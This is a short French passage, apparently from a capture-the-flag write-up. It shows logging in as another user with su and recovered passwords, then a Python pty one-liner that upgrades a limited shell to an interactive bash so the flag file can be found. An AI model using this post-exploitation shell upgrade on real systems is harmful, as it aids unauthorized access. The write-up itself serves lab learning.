Utilisons ces mots de passe pour se connecter en tant que frisitgod
````
su - USERLOGIN
````
su ne fonctionne qu'avec un tty
Upgrade le shell avec un tty grace à python :
````
python -c 'import pty; pty.spawn("/bin/bash")'
````
````
pwd
ls -al
````

Le flag est le nom d'un fichier d'historique.
